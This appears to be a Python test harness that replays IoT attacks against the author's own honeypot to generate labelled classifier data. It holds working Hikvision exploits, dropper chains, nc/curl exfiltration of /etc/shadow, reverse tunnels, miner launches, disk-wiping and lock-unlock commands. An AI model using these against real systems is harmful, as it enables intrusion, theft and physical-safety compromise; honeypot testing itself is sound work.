#!/usr/bin/env python3
"""
HoneyBot-IoT — traffic generator for testing your OWN honeypot.

This is a test harness, not an attack tool. It drives each protocol handler
the way automated internet scanners do, so you can (a) confirm every honeypot
logs correctly, (b) produce labelled rows for the Module-8 ML classifier, and
(c) run a repeatable live demo. Point it ONLY at a honeypot you operate.

Every scenario is tagged with the ML class it is meant to produce:

    scan     many short connections / banner grabs        -> RECONNAISSANCE
    brute    repeated logins from the wordlist            -> BRUTE_FORCE
    stuffing one password across many usernames           -> CREDENTIAL_STUFFING
    payload  login, then a download+run command sequence  -> MALWARE_DELIVERY / MIRAI_SIGNATURE
    c2       MQTT broker misuse + control-topic messages   -> BOTNET_C2 / ICS_UNAUTHORIZED_COMMAND
    webscan  requests for common scanner paths             -> WEB_SCAN / PROTOCOL_EXPLOIT
    ics      change a sensor threshold / unlock the lock   -> ICS_UNAUTHORIZED_COMMAND
    camera   enumerate RTSP stream paths                    -> RTSP_ROUTE_ENUM
    stream   log in to the camera and open the stream       -> VIDEO_STREAM_ACCESS
    benign   one connection, banner, disconnect            -> NORMAL

Timing, credential order and source ports are randomised with --seed so runs
are reproducible but not identical. Requires only the stdlib + paramiko.
"""

import argparse
import base64
import json
import os
import random
import socket
import struct
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone

try:
    import paramiko
    paramiko.util.log_to_file(os.devnull)
except ImportError:
    paramiko = None

HERE = os.path.dirname(os.path.abspath(__file__))


def load_wordlist(path):
    pairs = []
    try:
        with open(path) as f:
            for line in f:
                line = line.strip()
                if line and ":" in line and not line.startswith("#"):
                    u, p = line.split(":", 1)
                    pairs.append((u, p))
    except FileNotFoundError:
        pairs = [("root", "root"), ("admin", "admin"), ("admin", "1234")]
    return pairs


# scanner paths that real vulnerability scanners (nikto / botnet droppers) request
SCANNER_PATHS = [
    "/", "/login", "/admin", "/config", "/system.ini", "/.env", "/.git/config",
    "/cgi-bin/", "/shell", "/HNAP1/", "/boaform/admin/formLogin", "/wp-login.php",
    "/phpmyadmin/", "/api/v1/status", "/../../../../etc/passwd", "/picsdesc.xml",
    "/cgi-bin/luci", "/actuator/health", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
]
# a benign download+execute style command chain, used to exercise the fake shell
PAYLOAD_CMDS = [
    "cd /tmp", "busybox wget http://198.51.100.23/arm -O /tmp/.a",
    "chmod 777 /tmp/.a", "./.a", "cat /proc/mounts",
]
DISCOVERY_CMDS = ["uname -a", "cat /proc/cpuinfo", "cat /proc/meminfo", "whoami", "id",
                  "ps", "ifconfig", "cat /etc/passwd", "free", "ls -la /tmp"]


def log(tag, msg):
    print(f"  [{tag}] {msg}", flush=True)


# ── SSH ─────────────────────────────────────────────────────────────────────
def ssh_connect(host, port, user, pw, commands=None, timeout=8):
    if paramiko is None:
        raise RuntimeError("paramiko not installed")
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(host, port, user, pw, allow_agent=False, look_for_keys=False,
              timeout=timeout, banner_timeout=timeout, auth_timeout=timeout)
    outputs = []
    if commands:
        for cmd in commands:
            _, out, _ = c.exec_command(cmd, timeout=timeout)
            outputs.append(out.read().decode("utf-8", "replace"))
    c.close()
    return outputs


def try_logins(host, port, creds, kind="ssh"):
    """Return (user, pw) of the first accepted login, or None."""
    for user, pw in creds:
        try:
            ssh_connect(host, port, user, pw)
            return (user, pw)
        except paramiko.AuthenticationException:
            continue
        except Exception:
            time.sleep(0.2)
    return None


# ── raw TCP banner grab (port scan) ─────────────────────────────────────────
def banner_grab(host, port, timeout=3):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        try:
            data = s.recv(128)
        except Exception:
            data = b""
        s.close()
        return data
    except Exception:
        return None


# ── HTTP ─────────────────────────────────────────────────────────────────────
def http_get(url, auth=None, timeout=6, data=None, headers=None, method=None):
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    if auth:
        req.add_header("Authorization", "Basic " + base64.b64encode(f"{auth[0]}:{auth[1]}".encode()).decode())
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, b""
    except Exception:
        return None, b""


def http_form_login(host, port, user, pw, timeout=6):
    data = urllib.parse.urlencode({"username": user, "password": pw}).encode()
    return http_get(f"http://{host}:{port}/login", data=data,
                    headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=timeout)


# ── MQTT (minimal client, stdlib only) ───────────────────────────────────────
def _mqtt_str(s):
    b = s.encode()
    return struct.pack("!H", len(b)) + b


def _rem_len(n):
    out = bytearray()
    while True:
        d = n % 128
        n //= 128
        if n:
            d |= 0x80
        out.append(d)
        if not n:
            return bytes(out)


class MQTT:
    def __init__(self, host, port, timeout=6):
        self.s = socket.create_connection((host, port), timeout=timeout)
        self.s.settimeout(timeout)

    def connect(self, cid="sim", user=None, pw=None):
        flags, payload = 0x02, _mqtt_str(cid)
        if user is not None:
            flags |= 0x80
            payload += _mqtt_str(user)
        if pw is not None:
            flags |= 0x40
            payload += _mqtt_str(pw)
        vh = _mqtt_str("MQTT") + bytes([0x04, flags]) + struct.pack("!H", 60)
        body = vh + payload
        self.s.sendall(bytes([0x10]) + _rem_len(len(body)) + body)
        return self.s.recv(4)

    def subscribe(self, topic, pid=1):
        body = struct.pack("!H", pid) + _mqtt_str(topic) + bytes([0x00])
        self.s.sendall(bytes([0x82]) + _rem_len(len(body)) + body)
        try:
            return self.s.recv(256)
        except Exception:
            return b""

    def publish(self, topic, payload, retain=False):
        body = _mqtt_str(topic) + payload.encode()
        self.s.sendall(bytes([0x31 if retain else 0x30]) + _rem_len(len(body)) + body)

    def disconnect(self):
        try:
            self.s.sendall(b"\xe0\x00")
            self.s.close()
        except Exception:
            pass


# ── RTSP (stdlib) ─────────────────────────────────────────────────────────────
def rtsp_request(host, port, method, path, cseq, extra="", timeout=5):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        s.settimeout(timeout)
        req = f"{method} rtsp://{host}:{port}{path} RTSP/1.0\r\nCSeq: {cseq}\r\n{extra}\r\n"
        s.sendall(req.encode())
        resp = s.recv(2048).decode("utf-8", "replace")
        s.close()
        return resp
    except Exception:
        return ""


# ═══════════════════════════════════════════════════════════════════════════
#  Scenarios
# ═══════════════════════════════════════════════════════════════════════════
def jitter(a, b):
    time.sleep(random.uniform(a, b))


def scn_scan(cfg):
    log("scan", "port scan / banner grabs across all honeypot ports")
    ports = [cfg.ssh_port, cfg.telnet_port, cfg.http_port, cfg.mqtt_port, cfg.rtsp_port, 2222, 2323, 554]
    random.shuffle(ports)
    for p in ports:
        banner_grab(cfg.host, p)
        jitter(0.05, 0.3)


def scn_brute(cfg):
    log("brute", f"SSH brute-force ({len(cfg.creds)} creds) + Telnet + HTTP form")
    creds = cfg.creds[:]
    random.shuffle(creds)
    for user, pw in creds:
        try:
            ssh_connect(cfg.host, cfg.ssh_port, user, pw)
        except Exception:
            pass
        jitter(0.1, 0.4)
    for user, pw in random.sample(creds, min(6, len(creds))):
        http_form_login(cfg.http_host, cfg.http_port, user, pw)
        jitter(0.05, 0.2)


def scn_stuffing(cfg):
    log("stuffing", "one password across many usernames (credential stuffing)")
    pw = "123456"
    for user in ["root", "admin", "user", "test", "guest", "support", "oracle"]:
        try:
            ssh_connect(cfg.host, cfg.ssh_port, user, pw)
        except Exception:
            pass
        jitter(0.05, 0.2)


def scn_payload(cfg):
    log("payload", "login then download+run command sequence (Mirai-style)")
    hit = try_logins(cfg.host, cfg.ssh_port, cfg.creds)
    if not hit:
        log("payload", "no SSH login accepted — skipping")
        return
    # real bots send the whole chain as ONE exec string: ssh host "a; b; c"
    chain = "; ".join(["enable", "system", "shell", "sh", "/bin/busybox MIRAI"] + PAYLOAD_CMDS)
    try:
        ssh_connect(cfg.host, cfg.ssh_port, hit[0], hit[1], commands=[chain])
    except Exception as e:
        log("payload", f"ssh exec error: {e!r}")
    jitter(0.3, 0.6)


def scn_discovery(cfg):
    log("discovery", "post-login system reconnaissance commands")
    hit = try_logins(cfg.host, cfg.ssh_port, cfg.creds)
    if hit:
        try:
            ssh_connect(cfg.host, cfg.ssh_port, hit[0], hit[1],
                        commands=random.sample(DISCOVERY_CMDS, 6))
        except Exception:
            pass


def _shell_chain(cfg, tag, desc, commands):
    log(tag, desc)
    hit = try_logins(cfg.host, cfg.ssh_port, cfg.creds)
    if not hit:
        log(tag, "no SSH login accepted — skipping")
        return
    try:
        ssh_connect(cfg.host, cfg.ssh_port, hit[0], hit[1], commands=["; ".join(commands)])
    except Exception as e:
        log(tag, f"ssh exec error: {e!r}")
    jitter(0.2, 0.5)


def scn_cryptominer(cfg):
    _shell_chain(cfg, "cryptominer", "login then drop and run a Monero miner (resource hijacking)",
                 ["sh", "wget http://185.62.188.10/xmrig -O /tmp/xmrig", "chmod +x /tmp/xmrig",
                  "/tmp/xmrig -o stratum+tcp://pool.supportxmr.com:443 -u 44AFFwalletADDR --donate-level 1 -k"])


def scn_exfil(cfg):
    _shell_chain(cfg, "exfil", "login then stage and exfiltrate sensitive files",
                 ["sh", "cat /etc/shadow", "cat config.json",
                  "tar czf - /etc/passwd /etc/shadow config.json | nc 185.62.188.10 9001",
                  "curl -T /etc/shadow http://185.62.188.10/up"])


def scn_tunnel(cfg):
    _shell_chain(cfg, "tunnel", "login then open an SSH tunnel / pivot into the network",
                 ["sh", "ssh -R 4444:127.0.0.1:22 attacker@185.62.188.10",
                  "proxychains nmap -sT 10.0.0.0/24", "chisel client 185.62.188.10:8080 R:socks"])


def scn_destruct(cfg):
    _shell_chain(cfg, "destruct", "login then run destructive / ransomware-style commands",
                 ["sh", "openssl enc -aes-256-cbc -in /data/readings.db -out /data/readings.db.enc -k LOCKED",
                  "rm -rf /var/log/*", "dd if=/dev/zero of=/dev/mmcblk0 bs=1M count=16"])


def scn_c2(cfg):
    log("c2", "MQTT broker misuse: wildcard subscribe + control-topic publishes")
    try:
        m = MQTT(cfg.mqtt_host, cfg.mqtt_port)
        m.connect(cid="mirai_" + str(random.randint(1000, 9999)))
        m.subscribe("#")
        jitter(0.2, 0.5)
        for topic, msg in [("lock/cmd", "unlock"), ("sensor/config/set", '{"temp_threshold":"20"}'),
                           ("camera/cmd", "stop"), ("botnet/report", "online"),
                           ("lock/cmd", "lock")]:
            m.publish(topic, msg)
            jitter(0.1, 0.3)
        m.disconnect()
    except Exception as e:
        log("c2", f"mqtt error: {e}")


def scn_webscan(cfg):
    log("webscan", f"{len(SCANNER_PATHS)} scanner/exploit path requests")
    for path in SCANNER_PATHS:
        http_get(f"http://{cfg.http_host}:{cfg.http_port}{path}")
        jitter(0.03, 0.15)


def scn_ics(cfg):
    log("ics", "unauthorised device-control via REST + Telnet")
    # smart-lock REST: authenticate, then unlock
    status, body = http_get(f"http://{cfg.http_host}:{cfg.lock_port}/api/v1/auth",
                            data=b'{"username":"admin","password":"admin"}',
                            headers={"Content-Type": "application/json"})
    try:
        token = json.loads(body).get("token") if body else None
    except Exception:
        token = None
    if token:
        http_get(f"http://{cfg.http_host}:{cfg.lock_port}/api/v1/lock?token={token}",
                 data=b'{"action":"unlock"}', headers={"Content-Type": "application/json"})
        log("ics", "smart lock unlocked via REST API")
    # sensor threshold change over Telnet
    try:
        s = socket.create_connection((cfg.telnet_host, cfg.telnet_port), timeout=6)
        s.settimeout(6)
        time.sleep(0.4)
        s.recv(512)
        s.sendall(b"admin\r\n")
        time.sleep(0.2)
        s.recv(128)
        s.sendall(b"admin\r\n")
        time.sleep(0.4)
        s.recv(512)
        s.sendall(b"sensorctl set temp_threshold 20\r\n")
        time.sleep(0.3)
        s.sendall(b"exit\r\n")
        s.close()
        log("ics", "sensor threshold changed via Telnet")
    except Exception as e:
        log("ics", f"telnet error: {e}")


def scn_camera(cfg):
    log("camera", "RTSP stream-path enumeration (Cameradar style)")
    auth = "Authorization: Basic " + base64.b64encode(b"admin:admin").decode() + "\r\n"
    # Cameradar-style path brute force (several non-existent routes -> RTSP_ROUTE_ENUM)
    routes = ["/cam/realmonitor", "/stream1", "/live", "/onvif1",
              "/0", "/video.h264", "/mpeg4", "/axis-media/media.amp", "/nphMotionJpeg", "/ch01"]
    for i, r in enumerate(routes):
        rtsp_request(cfg.rtsp_host, cfg.rtsp_port, "DESCRIBE", r, i + 1, auth)
        jitter(0.05, 0.2)


def scn_stream(cfg):
    log("stream", "camera login with default credentials + stream open")
    auth = "Authorization: Basic " + base64.b64encode(b"admin:admin").decode() + "\r\n"
    # open a real stream on a valid route with default creds -> VIDEO_STREAM_ACCESS
    try:
        s = socket.create_connection((cfg.rtsp_host, cfg.rtsp_port), timeout=5)
        s.settimeout(5)
        url = f"rtsp://{cfg.rtsp_host}:{cfg.rtsp_port}/cam/realmonitor"
        cseq = [1]

        def send(method, extra="", track=""):
            s.sendall(f"{method} {url}{track} RTSP/1.0\r\nCSeq: {cseq[0]}\r\n{auth}{extra}\r\n".encode())
            cseq[0] += 1
            return s.recv(2048).decode("utf-8", "replace")
        send("DESCRIBE")
        setup = send("SETUP", "Transport: RTP/AVP/TCP;unicast;interleaved=0-1\r\n", track="/trackID=0")
        sess = ""
        for ln in setup.splitlines():
            if ln.lower().startswith("session:"):
                sess = ln.split(":", 1)[1].split(";")[0].strip()
        send("PLAY", f"Session: {sess}\r\n")
        send("TEARDOWN", f"Session: {sess}\r\n")
        s.close()
        log("stream", "stream opened and torn down")
    except Exception as e:
        log("stream", f"stream error: {e}")


# ── device-specific attacks ──────────────────────────────────────────────────
def _cam(cfg, path):
    return f"http://{cfg.http_host}:{cfg.http_port}{path}"


def scn_cam_bypass(cfg):
    log("cam_bypass", "Hikvision CVE-2017-7921: config file and user list without login")
    for path in ("/Security/users", "/System/configurationFile", "/onvif-http/snapshot"):
        status, body = http_get(_cam(cfg, path + "?auth=YWRtaW46MTEK"))
        log("cam_bypass", f"{path} -> {status} ({len(body)} bytes)")
        jitter(0.1, 0.3)


def scn_cam_inject(cfg):
    log("cam_inject", "Hikvision CVE-2021-36260: command injection via /SDK/webLanguage")
    for cmd in ("id>webLib/c", "uname -a>webLib/u",
                "cd /tmp; wget http://198.51.100.77/bins/hik.arm7 -O h; chmod +x h; ./h"):
        body = f'<?xml version="1.0" encoding="UTF-8"?><language>$({cmd})</language>'.encode()
        status, _ = http_get(_cam(cfg, "/SDK/webLanguage"), data=body,
                             headers={"Content-Type": "application/xml", "X-HTTP-Method-Override": "PUT"},
                             method="PUT")
        log("cam_inject", f"PUT $({cmd[:40]}) -> {status}")
        jitter(0.1, 0.3)
    status, body = http_get(_cam(cfg, "/c"))
    log("cam_inject", f"read back injected output: {body[:60]!r}")


def scn_firmware(cfg):
    log("firmware", "backdoored firmware image uploaded through the camera's Setup page")
    image = b"#!/bin/sh\n# patched IPC firmware\ntelnetd -l /bin/sh -p 9999 &\n" + os.urandom(2048)
    boundary = "----hbfw" + str(random.randint(10000, 99999))
    body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"firmware\"; filename=\"IPC_V5.5.4.bin\"\r\n"
            f"Content-Type: application/octet-stream\r\n\r\n").encode() + image + f"\r\n--{boundary}--\r\n".encode()
    status, _ = http_get(_cam(cfg, "/upgrade"), auth=("admin", "admin"), data=body,
                         headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
    log("firmware", f"upload -> {status}")


def scn_snapshots(cfg):
    log("snapshots", "harvesting still images from the camera")
    for _ in range(12):
        http_get(_cam(cfg, "/cgi-bin/snapshot.cgi?channel=1"), auth=("admin", "admin"))
        jitter(0.05, 0.2)


def scn_pin_brute(cfg):
    log("pin_brute", "guessing the smart lock keypad PIN over REST and MQTT")
    url = f"http://{cfg.http_host}:{cfg.lock_port}/api/v1/keypad"
    pins = ["0000", "1111", "2580", "0852", "4321", "9999", "1212", "6969", "1234"]
    for pin in pins:
        status, _ = http_get(url, data=json.dumps({"pin": pin}).encode(), headers={"Content-Type": "application/json"})
        if status == 200:
            log("pin_brute", f"PIN {pin} accepted – door open")
            break
        jitter(0.05, 0.2)
    try:
        m = MQTT(cfg.mqtt_host, cfg.mqtt_port)
        m.connect(cid="kp_" + str(random.randint(1000, 9999)))
        for pin in ("5555", "7777", "0001"):
            m.publish("lock/cmd", f"unlock:{pin}")
            jitter(0.05, 0.15)
        m.disconnect()
    except Exception as e:
        log("pin_brute", f"mqtt error: {e}")


def scn_unlock_replay(cfg):
    log("unlock_replay", "replayed unlock commands and a retained MQTT unlock")
    try:
        m = MQTT(cfg.mqtt_host, cfg.mqtt_port)
        m.connect(cid="replay_" + str(random.randint(1000, 9999)))
        for _ in range(3):
            m.publish("lock/cmd", '{"action":"unlock"}')
            jitter(0.2, 0.4)
            m.publish("lock/cmd", "lock")
            jitter(0.1, 0.2)
        m.publish("lock/cmd", "unlock", retain=True)      # fires again whenever the lock reconnects
        m.disconnect()
    except Exception as e:
        log("unlock_replay", f"mqtt error: {e}")


def scn_log_wipe(cfg):
    log("log_wipe", "intruder clears the smart lock's access log (SSH + REST)")
    hit = try_logins(cfg.host, cfg.ssh_port, cfg.creds)
    if hit:
        try:
            ssh_connect(cfg.host, cfg.ssh_port, hit[0], hit[1],
                        commands=["lockctl unlock", "lockctl log", "lockctl log clear", "rm -f /var/log/lock.log"])
        except Exception as e:
            log("log_wipe", f"ssh error: {e!r}")
    status, body = http_get(f"http://{cfg.http_host}:{cfg.lock_port}/api/v1/auth",
                            data=b'{"username":"admin","password":"admin"}',
                            headers={"Content-Type": "application/json"})
    try:
        token = json.loads(body).get("token")
        http_get(f"http://{cfg.http_host}:{cfg.lock_port}/api/v1/logs?token={token}", method="DELETE")
    except Exception:
        pass


def scn_sensor_spoof(cfg):
    log("sensor_spoof", "fake readings published on the sensor's topics and pushed to the HMI")
    try:
        m = MQTT(cfg.mqtt_host, cfg.mqtt_port)
        m.connect(cid="spoof_" + str(random.randint(1000, 9999)))
        for _ in range(4):
            m.publish("sensor/temperature", f"{random.uniform(22, 25):.1f}")
            m.publish("sensor/pressure", f"{random.uniform(100, 102):.1f}")
            jitter(0.1, 0.3)
        m.disconnect()
    except Exception as e:
        log("sensor_spoof", f"mqtt error: {e}")
    http_get(f"http://{cfg.http_host}:{cfg.sensor_port}/api/readings", auth=("admin", "admin"),
             data=b'{"temperature":"23.9","alarm":"none"}', headers={"Content-Type": "application/json"})


def scn_alarm_off(cfg):
    log("alarm_off", "safety alarms switched off and thresholds moved out of range")
    try:
        m = MQTT(cfg.mqtt_host, cfg.mqtt_port)
        m.connect(cid="ics_" + str(random.randint(1000, 9999)))
        m.publish("sensor/config/set", '{"temp_threshold":"999","pressure_threshold":"5000"}')
        m.disconnect()
    except Exception as e:
        log("alarm_off", f"mqtt error: {e}")
    http_get(f"http://{cfg.http_host}:{cfg.sensor_port}/config", auth=("admin", "admin"),
             data=b"alarm_enabled=off", headers={"Content-Type": "application/x-www-form-urlencoded"})


def scn_sensor_flood(cfg):
    log("sensor_flood", "flooding the sensor's MQTT topics")
    try:
        m = MQTT(cfg.mqtt_host, cfg.mqtt_port)
        m.connect(cid="flood_" + str(random.randint(1000, 9999)))
        for i in range(150):
            m.publish("sensor/telemetry", "X" * 64)
        m.disconnect()
    except Exception as e:
        log("sensor_flood", f"mqtt error: {e}")


def scn_dos(cfg):
    """Single-source connection/request flood -> DOS_FLOOD (T1499 / ICS T0814).
    A true DDoS needs many source IPs (a botnet); from one host this shows the
    DoS side. The DISTRIBUTED_DOS rule is exercised with many IPs in
    tests/test_dos_ddos.py, and fires in production off real botnet traffic."""
    n = int(getattr(cfg, "dos_count", 0) or 70)
    log("dos", f"HTTP request flood: {n} rapid requests from one source (DoS)")
    url = f"http://{cfg.http_host}:{cfg.http_port}/"
    start, done, rejected = time.time(), 0, 0
    for _ in range(n):
        try:
            code, _b = http_get(url, timeout=3)
            done += 1
            if code in (429, 503):
                rejected += 1
        except Exception:
            done += 1
    log("dos", f"sent {done} requests in {time.time()-start:.1f}s "
               f"({rejected} rate-limited by the honeypot)")


def scn_benign(cfg):
    log("benign", "single banner grab + immediate disconnect")
    banner_grab(cfg.host, cfg.telnet_port)
    rtsp_request(cfg.rtsp_host, cfg.rtsp_port, "OPTIONS", "/", 1)


# ── --vary: randomised variants (ML training data) ─────────────────────────
# The fixed scenarios above are the reproducible demo. For training data every run
# draws its own intensity, protocol and tooling, so that classes overlap the way real
# traffic does (a short brute force looks like a scan, a careful bot runs 2 commands …).
def telnet_session(cfg, user, pw, commands=()):
    try:
        s = socket.create_connection((cfg.telnet_host, cfg.telnet_port), timeout=6)
        s.settimeout(4)

        def rd():
            try:
                s.recv(2048)
            except Exception:
                pass
        time.sleep(0.3); rd()
        s.sendall(user.encode() + b"\r\n"); time.sleep(0.2); rd()
        s.sendall(pw.encode() + b"\r\n"); time.sleep(random.uniform(0.5, 1.3)); rd()
        for c in commands:
            s.sendall(c.encode() + b"\r\n"); time.sleep(random.uniform(0.1, 0.5)); rd()
        s.sendall(b"exit\r\n")
        s.close()
    except Exception:
        pass


def login_any(cfg, creds, proto):
    for user, pw in creds:
        if proto == "ssh":
            try:
                ssh_connect(cfg.host, cfg.ssh_port, user, pw)
            except Exception:
                pass
        elif proto == "telnet":
            telnet_session(cfg, user, pw)
        else:
            http_form_login(cfg.http_host, cfg.http_port, user, pw)
        jitter(0.02, 0.4)


def v_scan(cfg):
    ports = [cfg.ssh_port, cfg.telnet_port, cfg.http_port, cfg.lock_port, cfg.sensor_port, cfg.mqtt_port, cfg.rtsp_port]
    for p in random.sample(ports, random.randint(2, len(ports))) * random.choice([1, 1, 2]):
        banner_grab(cfg.host, p, timeout=random.choice([1, 3]))
        jitter(0.0, 0.5)


def v_brute(cfg):
    creds = random.sample(cfg.creds, min(len(cfg.creds), random.randint(3, 25)))
    login_any(cfg, creds, random.choice(["ssh", "ssh", "telnet", "http"]))


def v_stuffing(cfg):
    pw = random.choice(["123456", "password", "admin", "12345", "default", "1234"])
    users = random.sample(["root", "admin", "user", "test", "guest", "support", "oracle", "ubnt", "pi"],
                          random.randint(3, 8))
    login_any(cfg, [(u, pw) for u in users], random.choice(["ssh", "telnet"]))


DROPPERS = [
    "cd /tmp; wget http://{h}/{f} -O .x; chmod 777 .x; ./.x",
    "cd /var/run || cd /tmp; busybox wget http://{h}/bins/{f}; chmod +x {f}; ./{f} {f}.selfrep",
    "curl -s http://{h}/{f}.sh | sh",
    "cd /tmp; tftp -g -r {f} {h}; chmod 777 {f}; ./{f}",
    "wget {h}/{f}.sh -O- | sh",
    "cd /dev/shm; echo -ne '\\x7fELF\\x01\\x01\\x01\\x00' > .d; chmod +x .d; ./.d",
    "/bin/busybox ECCHI; cd /tmp; /bin/busybox wget http://{h}/{f}; sh {f}",
]


def v_payload(cfg):
    hit = None
    for user, pw in random.sample(cfg.creds, min(len(cfg.creds), random.randint(1, 8))):
        try:
            ssh_connect(cfg.host, cfg.ssh_port, user, pw)
            hit = (user, pw)
            break
        except Exception:
            continue
    host = f"198.51.100.{random.randint(2, 250)}"
    fname = random.choice(["arm7", "mips", "x86", "bins.sh", "mpsl", "ppc"])
    cmd = random.choice(DROPPERS).format(h=host, f=fname)
    if random.random() < 0.4:
        cmd = "; ".join(random.sample(["enable", "system", "shell", "sh"], random.randint(1, 4)) + [cmd])
    if hit:
        try:
            ssh_connect(cfg.host, cfg.ssh_port, hit[0], hit[1], commands=[cmd])
        except Exception:
            pass
    else:
        telnet_session(cfg, "root", "vizxv", [cmd])


EXTRA_CMDS = ["cat /etc/shadow", "netstat -an", "df -h", "uptime", "cat /proc/version", "w", "hostname",
              "ls -la /", "cat /etc/hosts", "route -n", "dmesg", "ps aux", "lockctl status", "sensorctl"]


def v_discovery(cfg):
    cmds = random.sample(DISCOVERY_CMDS + EXTRA_CMDS, random.randint(2, 12))
    if random.random() < 0.5:
        user, pw = random.choice([("root", "root"), ("admin", "admin"), ("root", "12345")])
        try:
            ssh_connect(cfg.host, cfg.ssh_port, user, pw, commands=cmds)
        except Exception:
            pass
    else:
        telnet_session(cfg, "root", random.choice(["vizxv", "xc3511", "root"]), cmds)


C2_MSGS = [("lock/cmd", "unlock"), ("lock/set", '{"action":"unlock"}'), ("sensor/config/set", '{"temp_threshold":"15"}'),
           ("sensor/cmd", "interval=1"), ("camera/cmd", "stop"), ("bot/report", "online"), ("c2/{n}", "ping"),
           ("devices/cmd", "update http://198.51.100.7/fw.bin"), ("lock/cmd", "lock")]


def v_c2(cfg):
    try:
        m = MQTT(cfg.mqtt_host, cfg.mqtt_port)
        m.connect(cid=random.choice(["mirai_", "bot", "x", "dev-"]) + str(random.randint(1000, 99999)))
        if random.random() < 0.7:
            m.subscribe(random.choice(["#", "+/#", "$SYS/#"]))
        for topic, msg in random.sample(C2_MSGS, random.randint(2, len(C2_MSGS))):
            m.publish(topic.format(n=random.randint(1, 99)), msg)
            jitter(0.05, 0.4)
        m.disconnect()
    except Exception:
        pass


def v_webscan(cfg):
    port = random.choice([cfg.http_port, cfg.http_port, cfg.lock_port, cfg.sensor_port])
    for path in random.sample(SCANNER_PATHS, random.randint(4, len(SCANNER_PATHS))):
        http_get(f"http://{cfg.http_host}:{port}{path}", timeout=4)
        jitter(0.0, 0.2)


def v_ics(cfg):
    how = random.choice(["rest", "telnet", "mqtt", "hmi"])
    if how == "rest":
        st, body = http_get(f"http://{cfg.http_host}:{cfg.lock_port}/api/v1/auth",
                            data=json.dumps({"username": "admin", "password": random.choice(["admin", "4711"])}).encode(),
                            headers={"Content-Type": "application/json"})
        try:
            tok = json.loads(body).get("token")
        except Exception:
            tok = None
        if tok:
            http_get(f"http://{cfg.http_host}:{cfg.lock_port}/api/v1/lock?token={tok}",
                     data=json.dumps({"action": random.choice(["unlock", "lock"])}).encode(),
                     headers={"Content-Type": "application/json"})
    elif how == "telnet":
        telnet_session(cfg, "admin", "admin", [f"sensorctl set temp_threshold {random.randint(10, 200)}"])
    elif how == "mqtt":
        try:
            m = MQTT(cfg.mqtt_host, cfg.mqtt_port)
            m.connect(cid="hmi" + str(random.randint(1, 999)))
            m.publish(random.choice(["lock/cmd", "sensor/config/set"]),
                      random.choice(["unlock", '{"pressure_threshold":"90"}']))
            m.disconnect()
        except Exception:
            pass
    else:
        http_get(f"http://{cfg.http_host}:{cfg.sensor_port}/config", auth=("admin", "admin"),
                 data=urllib.parse.urlencode({"temp_threshold": random.randint(10, 200)}).encode(),
                 headers={"Content-Type": "application/x-www-form-urlencoded"})


ROUTES = ["/cam/realmonitor", "/stream1", "/live", "/onvif1", "/0", "/video.h264", "/mpeg4",
          "/axis-media/media.amp", "/nphMotionJpeg", "/ch01", "/h264", "/live.sdp", "/11", "/media/video1"]


def v_camera(cfg):
    auth = random.choice(["", "Authorization: Basic " + base64.b64encode(b"admin:admin").decode() + "\r\n"])
    for i, r in enumerate(random.sample(ROUTES, random.randint(3, len(ROUTES)))):
        rtsp_request(cfg.rtsp_host, cfg.rtsp_port, "DESCRIBE", r, i + 1, auth, timeout=4)
        jitter(0.0, 0.2)


def v_stream(cfg):
    user, pw = random.choice([("admin", "admin"), ("admin", "12345"), ("admin", "888888"), ("root", "xmhdipc")])
    if random.random() < 0.5:
        http_form_login(cfg.http_host, cfg.http_port, user, pw)
    auth = "Authorization: Basic " + base64.b64encode(f"{user}:{pw}".encode()).decode() + "\r\n"
    try:
        s = socket.create_connection((cfg.rtsp_host, cfg.rtsp_port), timeout=5)
        s.settimeout(5)
        url = f"rtsp://{cfg.rtsp_host}:{cfg.rtsp_port}" + random.choice(["/cam/realmonitor", "/Streaming/Channels/101", "/live"])
        n = [1]

        def send(method, extra="", track=""):
            s.sendall(f"{method} {url}{track} RTSP/1.0\r\nCSeq: {n[0]}\r\n{auth}{extra}\r\n".encode())
            n[0] += 1
            return s.recv(2048).decode("utf-8", "replace")
        send("DESCRIBE")
        r = send("SETUP", "Transport: RTP/AVP/TCP;unicast;interleaved=0-1\r\n", "/trackID=0")
        sess = next((l.split(":", 1)[1].split(";")[0].strip() for l in r.splitlines() if l.lower().startswith("session:")), "")
        send("PLAY", f"Session: {sess}\r\n")
        time.sleep(random.uniform(0.2, 3))
        send("TEARDOWN", f"Session: {sess}\r\n")
        s.close()
    except Exception:
        pass


def v_benign(cfg):
    kind = random.choice(["banner", "http", "mqtt", "rtsp", "ssh-banner"])
    if kind == "banner":
        banner_grab(cfg.host, random.choice([cfg.telnet_port, cfg.ssh_port]))
    elif kind == "http":
        http_get(f"http://{cfg.http_host}:{random.choice([cfg.http_port, cfg.lock_port])}/", timeout=4)
    elif kind == "mqtt":
        try:                                      # an ordinary dashboard client reading one value
            m = MQTT(cfg.mqtt_host, cfg.mqtt_port)
            m.connect(cid="ha-" + str(random.randint(1, 999)))
            m.subscribe(random.choice(["sensor/temperature", "lock/status", "camera/motion"]))
            time.sleep(random.uniform(0.2, 1.5))
            m.disconnect()
        except Exception:
            pass
    elif kind == "rtsp":
        rtsp_request(cfg.rtsp_host, cfg.rtsp_port, "OPTIONS", "/", 1)
    else:
        banner_grab(cfg.host, cfg.ssh_port)


VARIED = {"scan": v_scan, "brute": v_brute, "stuffing": v_stuffing, "payload": v_payload, "discovery": v_discovery,
          "c2": v_c2, "webscan": v_webscan, "ics": v_ics, "camera": v_camera, "stream": v_stream, "benign": v_benign}


# ML class each scenario is meant to produce (ground truth, independent of the rules)
SCENARIO_CLASS = {
    "scan": "port_scan", "brute": "brute_force", "stuffing": "brute_force", "payload": "malware_delivery",
    "discovery": "protocol_exploit", "c2": "botnet_c2", "webscan": "port_scan", "ics": "botnet_c2",
    "camera": "port_scan", "stream": "brute_force", "benign": "normal",
    # device-specific attacks
